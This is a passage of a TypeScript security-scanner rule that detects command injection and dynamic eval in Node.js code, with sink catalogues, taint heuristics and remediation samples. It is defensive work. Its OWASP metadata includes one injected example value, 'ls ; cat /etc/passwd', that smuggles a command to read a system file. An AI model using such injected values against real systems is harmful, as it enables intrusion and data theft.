import * as t from '@babel/types';
import {
    RegleSecurite,
    Vulnerabilite,
    Correction,
    Severite,
    creerVulnerabilite,
    MetadonneesOWASP,
    RessourceApprentissage
} from '../types/Vulnerabilite';
import { NoeudAvecContexte } from '../analyseur/ParseurAST';
import { moteurTaintInterFonctions } from '../analyseur/MoteurTaintInterFonctions';
import { ContexteAnalyse } from '../types/Vulnerabilite';

/**
 * Types d'injection de commande détectés
 */
type TypeCommandInjection =
    | 'exec_interpolation'
    | 'exec_concatenation'
    | 'spawn_shell_true'
    | 'spawn_cmd_utilisateur'
    | 'execfile_interpolation'
    | 'fork_module_utilisateur'
    | 'shelljs_exec'
    | 'execa_interpolation'
    | 'eval_dynamique'
    | 'new_function'
    | 'vm_run'
    | 'settimeout_string'
    | 'util_promisify_exec';

/**
 * Descripteur d'un sink (point de consommation) d'exécution de commande
 */
interface SinkCommande {
    /** Nom de la méthode (partie finale) */
    nom: string;
    /** Nom complet du module ou préfixe attendu */
    prefixesModules: string[];
    /** Type fonctionnel */
    type: TypeCommandInjection;
    /** L'argument shell: true rend les args dangereux */
    shellTrueRendArgsDangereux?: boolean;
    /** Index de l'argument de commande (0-based) */
    indexArgCommande: number;
    /** La dangerosité est conditionnelle à l'option shell: true */
    conditionShellTrue?: boolean;
    /** Niveau de risque intrinsèque */
    risque: 'critique' | 'eleve';
    /** Description courte */
    description: string;
}

/**
 * Règle de détection d'injection de commande (Command Injection / RCE)
 *
 * Détecte toutes les surfaces d'exécution de commandes shell ou d'évaluation
 * de code dynamique susceptibles d'être alimentées par des entrées utilisateur.
 *
 * Référence OWASP : A03:2021 – Injection
 * CWE-78 : Improper Neutralization of Special Elements used in an OS Command
 * CWE-77 : Improper Neutralization of Special Elements used in a Command
 */
export class RegleCommandInjection implements RegleSecurite {
    // Identifiants
    id = 'command-injection';
    nom = 'Injection de commande (Command Injection / RCE)';
    description =
        'Détecte les exécutions de commandes shell, évaluations de code et constructions ' +
        'de processus qui utilisent des entrées utilisateur non validées, pouvant mener ' +
        'à une exécution de code arbitraire sur le serveur (RCE)';

    // Classification
    categorie = 'Injection';
    severiteParDefaut: Severite = 'CRITIQUE';
    tags = ['command-injection', 'rce', 'shell', 'eval', 'code-execution', 'owasp-a03', 'cwe-78'];

    // Configuration
    active = true;
    priorite = 98;

    // Métadonnées
    idOWASP = 'A03:2021';
    idCWE = 'CWE-78';
    references = [
        'https://owasp.org/www-community/attacks/Command_Injection',
        'https://cwe.mitre.org/data/definitions/78.html',
        'https://cwe.mitre.org/data/definitions/77.html',
        'https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html',
        'https://portswigger.net/web-security/os-command-injection',
        'https://nodejs.org/api/child_process.html'
    ];

    // -------------------------------------------------------------------------
    // Catalogue des sinks d'exécution de commandes
    // -------------------------------------------------------------------------

    private readonly sinksCommandes: SinkCommande[] = [
        // --- child_process ---
        {
            nom: 'exec',
            prefixesModules: ['child_process', 'cp', ''],
            type: 'exec_interpolation',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'child_process.exec() — exécute une commande dans un shell'
        },
        {
            nom: 'execSync',
            prefixesModules: ['child_process', 'cp', ''],
            type: 'exec_interpolation',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'child_process.execSync() — exécution synchrone dans un shell'
        },
        {
            nom: 'spawn',
            prefixesModules: ['child_process', 'cp'],
            type: 'spawn_cmd_utilisateur',
            indexArgCommande: 0,
            conditionShellTrue: true,
            shellTrueRendArgsDangereux: true,
            risque: 'critique',
            description: 'child_process.spawn() — dangereux si shell: true ou commande contrôlée'
        },
        {
            nom: 'spawnSync',
            prefixesModules: ['child_process', 'cp'],
            type: 'spawn_cmd_utilisateur',
            indexArgCommande: 0,
            conditionShellTrue: true,
            shellTrueRendArgsDangereux: true,
            risque: 'critique',
            description: 'child_process.spawnSync() — dangereux si shell: true ou commande contrôlée'
        },
        {
            nom: 'execFile',
            prefixesModules: ['child_process', 'cp'],
            type: 'execfile_interpolation',
            indexArgCommande: 0,
            risque: 'eleve',
            description: 'child_process.execFile() — dangereux si le chemin de fichier est contrôlé'
        },
        {
            nom: 'execFileSync',
            prefixesModules: ['child_process', 'cp'],
            type: 'execfile_interpolation',
            indexArgCommande: 0,
            risque: 'eleve',
            description: 'child_process.execFileSync() — version synchrone de execFile()'
        },
        {
            nom: 'fork',
            prefixesModules: ['child_process', 'cp'],
            type: 'fork_module_utilisateur',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'child_process.fork() — charge un module Node.js arbitraire si le chemin est contrôlé'
        },

        // --- shelljs ---
        {
            nom: 'exec',
            prefixesModules: ['shell', 'shelljs', 'sh'],
            type: 'shelljs_exec',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'shelljs.exec() — exécute dans un shell, même risque que child_process.exec'
        },
        {
            nom: 'run',
            prefixesModules: ['shell', 'shelljs', 'sh'],
            type: 'shelljs_exec',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'shelljs.run() — alias de exec dans certaines versions'
        },

        // --- execa ---
        {
            nom: 'execa',
            prefixesModules: ['execa', ''],
            type: 'execa_interpolation',
            indexArgCommande: 0,
            conditionShellTrue: true,
            risque: 'eleve',
            description: 'execa() — dangereux si utilisé avec template literal ou shell: true'
        },
        {
            nom: 'execaSync',
            prefixesModules: ['execa', ''],
            type: 'execa_interpolation',
            indexArgCommande: 0,
            conditionShellTrue: true,
            risque: 'eleve',
            description: 'execaSync() — version synchrone de execa()'
        },
        {
            nom: 'execaCommand',
            prefixesModules: ['execa', ''],
            type: 'execa_interpolation',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'execaCommand() — parse la chaîne entière comme commande shell'
        },
        {
            nom: 'execaCommandSync',
            prefixesModules: ['execa', ''],
            type: 'execa_interpolation',
            indexArgCommande: 0,
            risque: 'critique',
            description: 'execaCommandSync() — version synchrone de execaCommand()'
        },

        // --- cross-spawn ---
        {
            nom: 'spawn',
            prefixesModules: ['crossSpawn', 'cross-spawn', 'crossspawn'],
            type: 'spawn_cmd_utilisateur',
            indexArgCommande: 0,
            conditionShellTrue: true,
            risque: 'eleve',
            description: 'cross-spawn — même surface d\'attaque que child_process.spawn'
        }
    ];

    // -------------------------------------------------------------------------
    // Sources d'entrée utilisateur contrôlables
    // -------------------------------------------------------------------------

    private readonly sourcesRequete = [
        'req.params', 'req.query', 'req.body', 'req.headers', 'req.cookies',
        'request.params', 'request.query', 'request.body', 'request.headers',
        'ctx.params', 'ctx.query', 'ctx.request.body',
        'event.body', 'event.pathParameters', 'event.queryStringParameters'
    ];

    private readonly sourcesCLI = [
        'process.argv'
    ];

    /** Noms de variables heuristiques indiquant une entrée potentiellement contrôlée */
    private readonly nomsVariablesSuspects = [
        /^(cmd|command|commande|shellCmd|shellCommand|userCmd|userCommand)s?$/i,
        /^(payload|rawArg|arg|input|userInput|param|query|body)s?$/i,
        /^(script|expression|code|eval|exec|run)s?$/i,
        /^(filename|file|path|module|plugin)s?$/i
    ];

    /** Fonctions retournant clairement une entrée utilisateur */
    private readonly fonctionsSourceEntree = [
        'readline', 'readlineSync', 'prompt', 'getInput', 'getUserInput',
        'question', 'getParam', 'getQuery', 'getBody', 'readInput'
    ];

    // -------------------------------------------------------------------------
    // Méthode principale d'analyse
    // -------------------------------------------------------------------------

    analyser(noeud: any, contexteNoeud: NoeudAvecContexte, contexteAnalyse: ContexteAnalyse): Vulnerabilite[] {
        const vulns: Vulnerabilite[] = [];

        // Template literal avec interpolation dans un contexte de construction de commande
        // ex : const command = `echo ${format} && echo ${filename}`
        // → non détecté via CallExpression car c'est une VariableDeclarator, pas un appel
        if (t.isTemplateLiteral(noeud)) {
            const vuln = this.analyserTemplateLiteralCommande(noeud, contexteNoeud, contexteAnalyse);
            if (vuln) { vulns.push(vuln); }
            return vulns;
        }

        if (!t.isCallExpression(noeud)) {
            return vulns;
        }

        const appel = noeud as t.CallExpression;
        const nomComplet = this.obtenirNomCompletAppel(appel.callee);
        const nomMethode = this.obtenirNomMethode(appel.callee);

        // --- eval(), Function(), setTimeout/setInterval avec string ---
        const vulnEval = this.analyserEvalEtEquivalents(appel, nomMethode, nomComplet, contexteNoeud, contexteAnalyse);
        if (vulnEval) { vulns.push(vulnEval); return vulns; }

        // --- vm.runInNewContext(), vm.runInThisContext() ---
        const vulnVm = this.analyserVmRun(appel, nomMethode, nomComplet, contexteNoeud, contexteAnalyse);
        if (vulnVm) { vulns.push(vulnVm); return vulns; }

        // --- new Function(userInput) ---
        const vulnNewFunction = this.analyserNewFunction(noeud, contexteNoeud, contexteAnalyse);
        if (vulnNewFunction) { vulns.push(vulnNewFunction); return vulns; }

        // --- util.promisify(exec)(cmd) ---
        const vulnPromisify = this.analyserUtilPromisify(appel, nomComplet, contexteNoeud, contexteAnalyse);
        if (vulnPromisify) { vulns.push(vulnPromisify); return vulns; }

        // --- Sinks de commandes (exec, spawn, execa, shelljs, etc.) ---
        const sink = this.trouverSink(nomMethode, nomComplet);
        if (!sink) { return vulns; }

        const vuln = this.analyserSinkCommande(appel, sink, nomComplet, contexteNoeud, contexteAnalyse);
        if (vuln) { vulns.push(vuln); }

        return vulns;
    }

    // -------------------------------------------------------------------------
    // Analyse spécifique : eval() et équivalents
    // -------------------------------------------------------------------------

    private analyserEvalEtEquivalents(
        appel: t.CallExpression,
        nomMethode: string,
        _nomComplet: string,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        const nomMin = nomMethode.toLowerCase();

        // eval() — toujours dangereux sauf si l'argument est un littéral statique
        if (nomMin === 'eval') {
            if (appel.arguments.length === 0) { return null; }
            const arg = appel.arguments[0];
            if (t.isSpreadElement(arg) || t.isArgumentPlaceholder(arg)) { return null; }
            // eval("string_fixe") est mauvaise pratique mais pas une injection
            if (t.isStringLiteral(arg)) { return null; }
            if (!this.expressionEstDangereuse(arg, contexteNoeud)) { return null; }

            return this.creerVulnerabiliteCommande(
                appel, 'eval_dynamique',
                'eval() avec une expression dynamique — exécution de code JavaScript arbitraire possible',
                'CRITIQUE', 95, contexteNoeud, contexteAnalyse
            );
        }

        // setTimeout(string, delay) / setInterval(string, delay) — forme dépréciée
        if (nomMin === 'settimeout' || nomMin === 'setinterval') {
            if (appel.arguments.length === 0) { return null; }
            const arg = appel.arguments[0];
            if (t.isSpreadElement(arg) || t.isArgumentPlaceholder(arg)) { return null; }
            // Forme dangereuse uniquement si le 1er argument est une string dynamique
            if (!t.isStringLiteral(arg) &&
                (t.isTemplateLiteral(arg) || t.isBinaryExpression(arg) || t.isIdentifier(arg) || t.isMemberExpression(arg))) {
                if (this.expressionEstDangereuse(arg, contexteNoeud)) {
                    return this.creerVulnerabiliteCommande(
                        appel, 'settimeout_string',
                        `${nomMethode}() utilisé avec une chaîne dynamique (forme dépréciée équivalente à eval)`,
                        'HAUTE', 85, contexteNoeud, contexteAnalyse
                    );
                }
            }
        }

        return null;
    }

    // -------------------------------------------------------------------------
    // Analyse spécifique : vm.runInNewContext / vm.runInThisContext
    // -------------------------------------------------------------------------

    private analyserVmRun(
        appel: t.CallExpression,
        nomMethode: string,
        nomComplet: string,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        const sinksVm = ['runInNewContext', 'runInThisContext', 'runInContext', 'Script'];
        if (!sinksVm.includes(nomMethode)) { return null; }

        // Vérifier que c'est bien le module vm
        if (!nomComplet.toLowerCase().startsWith('vm.') && !nomComplet.toLowerCase().startsWith('vm ')) {
            // Heuristique : si nomMethode seul sans préfixe, ignorer
            if (!['runInNewContext', 'runInThisContext', 'runInContext'].includes(nomMethode)) {
                return null;
            }
        }

        if (appel.arguments.length === 0) { return null; }
        const arg = appel.arguments[0];
        if (t.isSpreadElement(arg) || t.isArgumentPlaceholder(arg)) { return null; }
        if (t.isStringLiteral(arg)) { return null; }
        if (!this.expressionEstDangereuse(arg, contexteNoeud)) { return null; }

        return this.creerVulnerabiliteCommande(
            appel, 'vm_run',
            `vm.${nomMethode}() avec du code dynamique — sandbox insuffisant, RCE possible`,
            'CRITIQUE', 92, contexteNoeud, contexteAnalyse
        );
    }

    // -------------------------------------------------------------------------
    // Analyse spécifique : new Function(userInput)
    // -------------------------------------------------------------------------

    private analyserNewFunction(
        noeud: t.Node,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        if (!t.isNewExpression(noeud)) { return null; }
        const newExpr = noeud as t.NewExpression;

        if (!t.isIdentifier(newExpr.callee) || newExpr.callee.name !== 'Function') { return null; }
        if (newExpr.arguments.length === 0) { return null; }

        // Le dernier argument est le corps de la fonction
        const dernierArg = newExpr.arguments[newExpr.arguments.length - 1];
        if (t.isSpreadElement(dernierArg) || t.isArgumentPlaceholder(dernierArg)) { return null; }
        if (t.isStringLiteral(dernierArg)) { return null; }
        if (!this.expressionEstDangereuse(dernierArg, contexteNoeud)) { return null; }

        return this.creerVulnerabiliteCommande(
            newExpr, 'new_function',
            'new Function(userInput) — crée et exécute une fonction avec du code contrôlé par l\'utilisateur',
            'CRITIQUE', 93, contexteNoeud, contexteAnalyse
        );
    }

    // -------------------------------------------------------------------------
    // Analyse spécifique : util.promisify(exec)(cmd)
    // -------------------------------------------------------------------------

    private analyserUtilPromisify(
        appel: t.CallExpression,
        _nomComplet: string,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        // Pattern : promisify(exec) retourne une fonction → appel imbriqué
        // Détecté comme CallExpression dont la callee est elle-même un CallExpression
        if (!t.isCallExpression(appel.callee)) { return null; }

        const appelInterieur = appel.callee as t.CallExpression;
        const nomInterieur = this.obtenirNomMethode(appelInterieur.callee);

        if (nomInterieur !== 'promisify') { return null; }

        // Vérifier que promisify wrappait exec ou execSync
        if (appelInterieur.arguments.length === 0) { return null; }
        const argPromisify = appelInterieur.arguments[0];
        if (t.isSpreadElement(argPromisify) || t.isArgumentPlaceholder(argPromisify)) { return null; }

        const nomFonctionWrappee = t.isIdentifier(argPromisify)
            ? argPromisify.name.toLowerCase()
            : this.obtenirNomCompletAppel(argPromisify).toLowerCase();

        if (!['exec', 'execsync', 'spawn', 'spawnsync'].some(s => nomFonctionWrappee.includes(s))) {
            return null;
        }

        // Vérifier que l'argument de commande est dangereux
        if (appel.arguments.length === 0) { return null; }
        const argCommande = appel.arguments[0];
        if (t.isSpreadElement(argCommande) || t.isArgumentPlaceholder(argCommande)) { return null; }
        if (t.isStringLiteral(argCommande)) { return null; }
        if (!this.expressionEstDangereuse(argCommande, contexteNoeud)) { return null; }

        return this.creerVulnerabiliteCommande(
            appel, 'util_promisify_exec',
            `util.promisify(${nomFonctionWrappee})() avec une commande dynamique — RCE via shell`,
            'CRITIQUE', 90, contexteNoeud, contexteAnalyse
        );
    }

    // -------------------------------------------------------------------------
    // Analyse des sinks de commandes (exec, spawn, execa, etc.)
    // -------------------------------------------------------------------------

    private analyserSinkCommande(
        appel: t.CallExpression,
        sink: SinkCommande,
        nomComplet: string,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        if (appel.arguments.length === 0) { return null; }

        // --- spawn / spawnSync avec shell: true ---
        if (sink.conditionShellTrue) {
            const optionShellTrue = this.optionShellTruePresente(appel);

            if (optionShellTrue && sink.shellTrueRendArgsDangereux) {
                // Avec shell: true, TOUS les arguments (y compris l'array args) sont dangereux
                const argsDangereux = appel.arguments.some((arg) => {
                    if (t.isSpreadElement(arg) || t.isArgumentPlaceholder(arg)) { return false; }
                    return this.expressionEstDangereuse(arg, contexteNoeud);
                });

                if (argsDangereux) {
                    return this.creerVulnerabiliteCommande(
                        appel, 'spawn_shell_true',
                        `${nomComplet}() avec shell: true et des arguments dynamiques — ` +
                        'le shell interprète les métacaractères, RCE possible',
                        'CRITIQUE', 93, contexteNoeud, contexteAnalyse
                    );
                }
            }

            // Sans shell: true → vérifier uniquement le 1er argument (nom de commande)
            const argCommande = appel.arguments[sink.indexArgCommande];
            if (!argCommande || t.isSpreadElement(argCommande) || t.isArgumentPlaceholder(argCommande)) {
                return null;
            }
            if (t.isStringLiteral(argCommande)) { return null; }
            if (!this.expressionEstDangereuse(argCommande, contexteNoeud)) { return null; }

            return this.creerVulnerabiliteCommande(
                appel, sink.type,
                `${nomComplet}() avec un nom de commande contrôlé par l\'utilisateur — ` +
                'exécution de binaire arbitraire possible',
                sink.risque === 'critique' ? 'CRITIQUE' : 'HAUTE',
                88, contexteNoeud, contexteAnalyse
            );
        }

        // --- exec, execSync, execFile, fork, shelljs, execa ---
        const argCommande = appel.arguments[sink.indexArgCommande];
        if (!argCommande || t.isSpreadElement(argCommande) || t.isArgumentPlaceholder(argCommande)) {
            return null;
        }

        // Littéral statique → pas vulnérable
        if (t.isStringLiteral(argCommande)) { return null; }

        // Template literal sans expression → pas vulnérable
        if (t.isTemplateLiteral(argCommande) && argCommande.expressions.length === 0) { return null; }

        if (!this.expressionEstDangereuse(argCommande, contexteNoeud)) { return null; }

        const typeDetecte = this.determinerTypeDetaille(argCommande, sink.type);
        const confidence = t.isTemplateLiteral(argCommande) ? 95
            : t.isBinaryExpression(argCommande) ? 92
            : 85;

        return this.creerVulnerabiliteCommande(
            appel, typeDetecte,
            `${sink.description} avec une commande contrôlée par l\'utilisateur — injection de commande possible`,
            sink.risque === 'critique' ? 'CRITIQUE' : 'HAUTE',
            confidence, contexteNoeud, contexteAnalyse
        );
    }

    // -------------------------------------------------------------------------
    // Analyse spécifique : template literal de construction de commande
    // ex : const command = `echo ${format} && echo ${filename}`
    // -------------------------------------------------------------------------

    private analyserTemplateLiteralCommande(
        noeud: t.TemplateLiteral,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite | null {
        if (noeud.expressions.length === 0) { return null; }

        const aDangereuseExpression = noeud.expressions.some(e =>
            t.isExpression(e) && this.expressionEstDangereuse(e, contexteNoeud)
        );
        if (!aDangereuseExpression) { return null; }

        // Hors d'un exec(), seul le nom désigne une commande : un « ; » ou une variable
        // « query » se trouvent aussi dans du SQL ou du HTML. exec(variable) est suivi par le sink.
        const ligneCode = this.extraireCodeLigne(contexteAnalyse.contenu, contexteNoeud.position.debut.ligne);
        const nomVar = ligneCode.match(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=/)?.[1] ?? '';
        if (!/^(shell|user)?(cmd|command|commande)s?$/i.test(nomVar)) { return null; }

        return this.creerVulnerabiliteCommande(
            noeud, 'exec_interpolation',
            'Construction d\'une commande shell par interpolation de template — ' +
            'des données utilisateur non validées sont incluses dans la commande',
            'CRITIQUE', 90, contexteNoeud, contexteAnalyse
        );
    }

    // -------------------------------------------------------------------------
    // Détection des entrées utilisateur contrôlables
    // -------------------------------------------------------------------------

    private expressionEstDangereuse(
        expr: t.Node,
        contexteNoeud: NoeudAvecContexte
    ): boolean {
        // Appel à une fonction du projet qui renvoie une entrée utilisateur : getId(req)
        if (moteurTaintInterFonctions.appelRetourneEntree(expr, contexteNoeud)) {
            return true;
        }

        // Littéraux statiques → jamais dangereux
        if (t.isStringLiteral(expr) || t.isNumericLiteral(expr) ||
            t.isBooleanLiteral(expr) || t.isNullLiteral(expr)) {
            return false;
        }

        // Template literal avec expressions dynamiques
        if (t.isTemplateLiteral(expr)) {
            return expr.expressions.length > 0 && expr.expressions.some(e =>
                t.isExpression(e) && this.expressionEstDangereuse(e, contexteNoeud)
            );
        }

        // Concaténation de chaînes — toujours suspect si une partie vient de l'utilisateur
        if (t.isBinaryExpression(expr) && expr.operator === '+') {
            return this.expressionEstDangereuse(expr.left, contexteNoeud) ||
                   this.expressionEstDangereuse(expr.right, contexteNoeud);
        }

        // Accès membre : req.query.cmd, process.argv[2], etc.
        if (t.isMemberExpression(expr)) {
            const nomComplet = this.obtenirNomCompletMembre(expr);
            if (this.sourcesRequete.some(s => nomComplet.startsWith(s))) { return true; }
            if (this.sourcesCLI.some(s => nomComplet.startsWith(s))) { return true; }
            // process.env.* peut être injecté via l'environnement
            if (nomComplet.startsWith('process.env.')) { return true; }
        }

        // Identifiant : variable issue de l'utilisateur ou nom suspect
        if (t.isIdentifier(expr)) {
            const nom = expr.name;
            if (this.nomsVariablesSuspects.some(p => p.test(nom))) { return true; }

            // Remonter à la déclaration pour suivi de flux
            const declaration = contexteNoeud.portee.get(nom);
            if (declaration && t.isVariableDeclarator(declaration) && declaration.init) {
                const init = declaration.init;
                // Déjà passé par une whitelist (vérification explicite) → ok
                if (this.declarationPasseParWhitelist(declaration)) { return false; }
                return this.expressionEstDangereuse(init, contexteNoeud);
            }
        }

        // Appel de fonction retournant une entrée utilisateur
        if (t.isCallExpression(expr)) {
            const nomAppel = this.obtenirNomMethode(expr.callee).toLowerCase();
            if (this.fonctionsSourceEntree.some(f => nomAppel.includes(f.toLowerCase()))) {
                return true;
            }
            // Appel avec arguments eux-mêmes dangereux (ex: format(cmd, userInput))
            return expr.arguments.some(arg =>
                !t.isSpreadElement(arg) && !t.isArgumentPlaceholder(arg) &&
                t.isExpression(arg) && this.expressionEstDangereuse(arg, contexteNoeud)
            );
        }

        // Expression conditionnelle : userInput ? cmd1 : cmd2
        if (t.isConditionalExpression(expr)) {
            return this.expressionEstDangereuse(expr.consequent, contexteNoeud) ||
                   this.expressionEstDangereuse(expr.alternate, contexteNoeud);
        }

        // Opérateur logique : a || b → si a est dangereux
        if (t.isLogicalExpression(expr)) {
            return this.expressionEstDangereuse(expr.left, contexteNoeud) ||
                   this.expressionEstDangereuse(expr.right, contexteNoeud);
        }

        return false;
    }

    // -------------------------------------------------------------------------
    // Détection de l'option shell: true dans les arguments
    // -------------------------------------------------------------------------

    private optionShellTruePresente(appel: t.CallExpression): boolean {
        // L'option est généralement le 3ème argument (index 2) pour spawn(cmd, args, options)
        // ou le 2ème (index 1) pour spawn(cmd, options)
        for (let i = 1; i < appel.arguments.length; i++) {
            const arg = appel.arguments[i];
            if (t.isSpreadElement(arg) || t.isArgumentPlaceholder(arg)) { continue; }
            if (t.isObjectExpression(arg)) {
                for (const prop of arg.properties) {
                    if (!t.isObjectProperty(prop)) { continue; }
                    const cleProp = t.isIdentifier(prop.key) ? prop.key.name
                        : t.isStringLiteral(prop.key) ? prop.key.value : '';
                    if (cleProp === 'shell') {
                        if (t.isBooleanLiteral(prop.value) && prop.value.value === true) {
                            return true;
                        }
                        // shell: "bash", shell: "/bin/sh" → aussi dangereux
                        if (t.isStringLiteral(prop.value)) {
                            return true;
                        }
                    }
                }
            }
        }
        return false;
    }

    // -------------------------------------------------------------------------
    // Détection d'une whitelist explicite
    // -------------------------------------------------------------------------

    private declarationPasseParWhitelist(declaration: t.VariableDeclarator): boolean {
        if (!declaration.init) { return false; }
        const init = declaration.init;
        // Pattern : WHITELIST[userInput] ou ALLOWED_COMMANDS[cmd]
        if (t.isMemberExpression(init)) {
            const nomObjet = t.isIdentifier(init.object) ? init.object.name.toUpperCase() : '';
            if (/WHITELIST|ALLOWLIST|ALLOWED|SAFE_/.test(nomObjet)) { return true; }
        }
        // Pattern : Object.values(WHITELIST).includes(cmd) → pas directement une déclaration
        return false;
    }

    // -------------------------------------------------------------------------
    // Recherche de sink correspondant
    // -------------------------------------------------------------------------

    private trouverSink(nomMethode: string, nomComplet: string): SinkCommande | null {
        for (const sink of this.sinksCommandes) {
            if (sink.nom.toLowerCase() !== nomMethode.toLowerCase()) { continue; }

            // Vérifier le préfixe de module (child_process.exec, shell.exec, etc.)
            const nomCompletMin = nomComplet.toLowerCase();
            const correspondancePrefixe = sink.prefixesModules.some(prefixe => {
                if (prefixe === '') { return true; } // Fonctions globales (execa importée directement)
                return nomCompletMin.startsWith(prefixe.toLowerCase() + '.');
            });

            if (correspondancePrefixe) { return sink; }

            // Si le nom de méthode seul correspond et qu'un des préfixes est vide → match global
            if (sink.prefixesModules.includes('') && sink.nom.toLowerCase() === nomMethode.toLowerCase()) {
                return sink;
            }
        }
        return null;
    }

    // -------------------------------------------------------------------------
    // Détermination du type précis selon la forme de l'argument
    // -------------------------------------------------------------------------

    private determinerTypeDetaille(arg: t.Node, typeDefaut: TypeCommandInjection): TypeCommandInjection {
        if (t.isTemplateLiteral(arg)) { return 'exec_interpolation'; }
        if (t.isBinaryExpression(arg)) { return 'exec_concatenation'; }
        return typeDefaut;
    }

    // -------------------------------------------------------------------------
    // Création de la vulnérabilité
    // -------------------------------------------------------------------------

    private creerVulnerabiliteCommande(
        _noeud: t.Node,
        type: TypeCommandInjection,
        message: string,
        severite: Severite,
        confidence: number,
        contexteNoeud: NoeudAvecContexte,
        contexteAnalyse: ContexteAnalyse
    ): Vulnerabilite {
        const metadonneesOWASP: MetadonneesOWASP = {
            idOWASP: 'A03:2021',
            categorieOWASP: 'Injection',
            titreOWASP: 'OS Command Injection',
            descriptionOWASP:
                'Une injection de commande permet à un attaquant d\'exécuter des commandes arbitraires ' +
                'sur le système d\'exploitation hôte. Cette vulnérabilité survient quand des données ' +
                'non fiables sont incluses dans une commande système sans neutralisation appropriée.',
            impactPotentiel:
                'Exécution de code arbitraire sur le serveur (RCE), compromission totale du système, ' +
                'exfiltration de données, déploiement de malwares, pivotement réseau, ' +
                'déni de service, destruction de données.',
            vecteurAttaque:
                'L\'attaquant insère des métacaractères shell (; | & ` $() && ||) dans une entrée ' +
                'utilisateur qui est ensuite concaténée dans une commande système. ' +
                'Exemple : "ls " + req.query.dir → "ls ; cat /etc/passwd".',
            contreMesures: [
                'Utiliser spawn() avec un tableau d\'arguments séparés (jamais shell: true avec entrée utilisateur)',
                'Maintenir une liste blanche (whitelist) des commandes et arguments autorisés',
                'Éviter d\'exécuter des commandes shell — utiliser des alternatives Node.js natives',
                'Ne jamais concaténer ou interpoler des entrées utilisateur dans des commandes',
                'Utiliser shellEscape() si l\'exécution shell est absolument nécessaire',
                'Appliquer le principe de moindre privilège pour le processus Node.js'
            ]
        };

        const ressources: RessourceApprentissage[] = [
            {
                titre: 'OWASP OS Command Injection Defense Cheat Sheet',
                url: 'https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html',
                type: 'cheatsheet'
            },
            {
                titre: 'PortSwigger - OS Command Injection',
                url: 'https://portswigger.net/web-security/os-command-injection',
                type: 'tutoriel'
            },
            {
                titre: 'Node.js child_process — bonnes pratiques de sécurité',
                url: 'https://nodejs.org/api/child_process.html',
                type: 'documentation'
            },
            {
                titre: 'CWE-78 - OS Command Injection',
                url: 'https://cwe.mitre.org/data/definitions/78.html',
                type: 'documentation'
            }
        ];

        const codeVulnerable = this.extraireCodeLigne(contexteAnalyse.contenu, contexteNoeud.position.debut.ligne);

        const vuln = creerVulnerabilite({
            idRegle: this.id,
            nom: `Injection de commande — ${this.obtenirNomType(type)}`,
            categorie: this.categorie,
            severite,
            confidence,
            fichier: contexteAnalyse.fichier,
            ligne: contexteNoeud.position.debut.ligne,
            colonne: contexteNoeud.position.debut.colonne,
            message,
            descriptionDetaillee: this.obtenirDescriptionDetaillee(type),
            impactSecurite:
                'Exécution de commandes arbitraires sur le serveur avec les privilèges du processus Node.js. ' +
                'Peut mener à la compromission complète du serveur, l\'exfiltration de données ' +
                'ou l\'installation de portes dérobées.',
            scenarioAttaque: this.obtenirScenarioAttaque(type),
            codeVulnerable,
            metadonneesOWASP,
            ressources,
            complexiteExploitation: 'FAIBLE',
            impactMetier: 'ELEVE',
            cvssScore: severite === 'CRITIQUE' ? 9.8 : 8.1
        });

        vuln.correction = this.genererCorrection(vuln) ?? undefined;
        vuln.correctionsAlternatives = this.genererCorrectionsAlternatives(type);

        return vuln;
    }

    // -------------------------------------------------------------------------
    // Génération des corrections
    // -------------------------------------------------------------------------

    genererCorrection(vulnerabilite: Vulnerabilite, _proprieteDangereuse?: any): Correction | null {
        const type = this.extraireTypeDepuisNom(vulnerabilite.nom);
        return this.genererCorrectionPrincipale(type);
    }

    private genererCorrectionPrincipale(type: TypeCommandInjection): Correction {
        if (type === 'eval_dynamique' || type === 'new_function' || type === 'vm_run') {
            return {
                description: 'Remplacer eval/new Function/vm.run par une logique déterministe ou un parseur dédié',
                code: [
                    `const OPERATIONS: Record<string, (a: number, b: number) => number> = {`,
                    `  'add': (a, b) => a + b,`,
                    `  'subtract': (a, b) => a - b,`,
                    `  'multiply': (a, b) => a * b,`,
                    `};`,
                    `const op = OPERATIONS[req.body.operation];`,
                    `if (!op) throw new Error('Opération non autorisée');`,
                    `const result = op(a, b);`
                ].join('\n'),
                type: 'remplacement'
            };
        }

        return {
            description: 'Utiliser spawn() avec un tableau d\'arguments séparés sans shell: true',
            code: [
                `import { spawn } from 'child_process';`,
                ``,
                `const COMMANDES_AUTORISEES = new Set(['git', 'ls', 'cat']);`,
                `const BRANCHES_AUTORISEES = /^[a-zA-Z0-9\\/\\-_.]+$/;`,
                ``,
                `function executerCommande(cmd: string, args: string[]): Promise<string> {`,
                `  if (!COMMANDES_AUTORISEES.has(cmd)) {`,
                `    throw new Error(\`Commande non autorisée : \${cmd}\`);`,
                `  }`,
                `  for (const arg of args) {`,
                `    if (!BRANCHES_AUTORISEES.test(arg)) {`,
                `      throw new Error(\`Argument invalide : \${arg}\`);`,
                `    }`,
                `  }`,
                `  return new Promise((resolve, reject) => {`,
                `    const proc = spawn(cmd, args, { shell: false });`,
                `    let stdout = '';`,
                `    proc.stdout.on('data', d => stdout += d);`,
                `    proc.on('close', code => code === 0 ? resolve(stdout) : reject(new Error(\`Code \${code}\`)));`,
                `  });`,
                `}`,
                ``,
                `const branch = req.query.branch as string;`,
